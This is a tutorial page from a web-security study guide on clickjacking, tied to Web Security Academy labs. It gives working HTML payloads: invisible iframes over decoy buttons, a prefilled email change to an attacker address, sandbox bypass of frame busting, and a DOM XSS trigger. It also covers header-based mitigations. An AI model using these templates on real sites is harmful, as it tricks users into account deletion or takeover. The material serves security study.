[Home](../README.md) / [All topics](README.md) / Browser attacks

# Clickjacking

> **In plain words:** You think you are clicking one thing, but you are clicking something hidden.

**On this page:** [What it is](#what-it-is) · [Basic lab](#basic-lab) · [Clickbandit](#clickbandit) · [Variations](#variations) · [Mitigation](#mitigation)

## What it is

The attacker loads a real site in an invisible frame and places it over a decoy page. The victim clicks "Win a prize" but really presses a button on the hidden site.

**Difference from CSRF:** clickjacking needs the victim to click. CSRF sends a complete request without that click.

## Basic lab

1. Log in and find the **Delete account** button.
2. On the exploit server, place a decoy over the hidden page:

```html
<style>
iframe { position:relative; width:1500px; height:700px; opacity:0.1; z-index:2; }
div { position:absolute; top:535px; left:220px; z-index:1; }
</style>
<div>CLICK ME</div>
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account"></iframe>
```

3. Adjust `top` and `left` until "CLICK ME" sits under the button.
4. Lower the opacity to hide the frame, then deliver it.

## Clickbandit

Burp's [Clickbandit](https://portswigger.net/burp/documentation/desktop/tools/clickbandit) records your clicks and builds the proof of concept for you.

## Variations

Each one uses the basic template with the changes shown.

### Prefilled form

Some forms accept values from the URL, so the attacker fills in the form and the victim only clicks **Submit**. Use `top:490px` and this address:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account?email=hacker@attacker-website.com"></iframe>
```

### Frame busting scripts

Some sites use JavaScript to stop framing. These scripts may:

- Check that the page is the top window
- Make all frames visible
- Block clicks on invisible frames
- Warn the user

The `sandbox` attribute can disable them. Leaving out `allow-top-navigation` prevents the page from breaking out:

```html
<iframe sandbox="allow-forms" src="https://YOUR-LAB-ID.web-security-academy.net/my-account?email=hacker@attacker-website.com"></iframe>
```

### Combined with DOM XSS

If the site also has a DOM XSS flaw, the click can trigger it. Use `top:815px; left:40px` and:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/feedback?name=<img src=1 onerror=print()>&email=hacker@attacker-website.com&subject=test&message=test#feedbackResult"></iframe>
```

### Several clicks

Some actions need a confirmation, so the attacker uses two decoys:

```html
<style>
iframe { position:relative; width:1000px; height:900px; opacity:0.1; z-index:2; }
.firstClick, .secondClick { position:absolute; top:515px; left:50px; z-index:1; }
.secondClick { top:315px; left:210px; }
</style>
<div class="firstClick">CLICK ME FIRST</div>
<div class="secondClick">CLICK ME NEXT</div>
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account"></iframe>
```

## Mitigation

Frame busting scripts are not enough. Use response headers.

### X-Frame-Options

```http
X-Frame-Options: deny
X-Frame-Options: sameorigin
```

Choose one. An older `allow-from` option exists, but modern browsers do not support it.

### Content Security Policy

```http
Content-Security-Policy: frame-ancestors 'none';
Content-Security-Policy: frame-ancestors 'self';
Content-Security-Policy: frame-ancestors normal-website.com;
```

Choose one. `'none'` works like `deny`, and `'self'` is similar to `sameorigin`. Test the policy and use it as one of several layers.

---

Previous: [Cross-site request forgery (CSRF)](23-csrf.md) | Next: [Cross-origin resource sharing (CORS)](25-cors.md)
